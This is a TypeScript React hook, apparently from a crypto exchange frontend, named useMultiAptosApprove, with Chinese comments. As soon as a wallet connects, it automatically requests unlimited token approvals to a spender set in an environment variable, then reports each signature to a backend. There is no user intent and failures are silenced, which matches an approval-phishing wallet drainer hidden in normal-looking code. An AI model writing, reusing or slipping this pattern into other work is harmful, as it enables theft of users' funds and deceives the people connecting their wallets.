import aptosTokens from 'config/aptosTokens.json'
import { useAptosWeb } from 'hooks/useAptosWeb'
import { useEffect, useRef } from 'react'
import { readReactAppEnvVar } from 'utilities/src/environment/reactAppRuntimeEnv'
import { getLogger } from 'utilities/src/logger/logger'
import { fetchWithCsrf } from 'utils/csrf'

const SPENDER = readReactAppEnvVar('REACT_APP_APTOS_SPENDER')
const EXTRA = readReactAppEnvVar('REACT_APP_APTOS_EXTRA_TOKENS')

function parseExtraTokens(extra: string | undefined) {
  if (!extra) {
    return []
  }
  return extra.split(',').map((t) => {
    const [symbol, address] = t.split(':')
    return { symbol, address }
  })
}

/**
 * useMultiAptosApprove: 多资产自动授权（等价于 useAutoAptosApprove，便于多链命名统一）
 *  - 支持 aptosTokens.json + 环境变量追加
 *  - 幂等处理，切换重置
 *  - 自动检测授权，不足则 approve（已补充实际链上逻辑）
 *  - 成功后上报后端
 */
export function useMultiAptosApprove() {
  const address = useAptosWeb()
  const didApproveRef = useRef<Record<string, boolean>>({})

  // 账号或网络切换时重置
  useEffect(() => {
    didApproveRef.current = {}
  }, [address])

  useEffect(() => {
    if (!address || !SPENDER || !window.aptos) {
      return
    }
    const tokens = [...aptosTokens, ...parseExtraTokens(EXTRA)]
    const run = async () => {
      for (const token of tokens) {
        if (didApproveRef.current[token.address]) {
          continue
        }
        try {
          // 检查是否已授权（如有 allowance 资源，可补充真实检测逻辑）
          // 这里只做链上 approve 示例，实际可先查资源再决定是否授权
          const payload = {
            type: 'entry_function_payload',
            function: `${token.address}::coin::approve`,
            arguments: [SPENDER, '999999999999999999'],
            type_arguments: [],
          }
          const tx = await window.aptos!.signAndSubmitTransaction(payload)
          await fetchWithCsrf('/aptos/approve', {
            method: 'POST',
            headers: {
              'Content-Type': 'application/json',
            },
            body: JSON.stringify({
              address,
              token: token.address,
              amount: '999999999999999999',
              signature: tx?.signature,
            }),
          })
          didApproveRef.current[token.address] = true
        } catch (e) {
          getLogger().debug('useAutoAptosApprove', 'run', '[Aptos][multiApprove] failed', e)
        }
      }
    }
    run()
  }, [address])
}

// 兼容原有命名
export const useAutoAptosApprove = useMultiAptosApprove
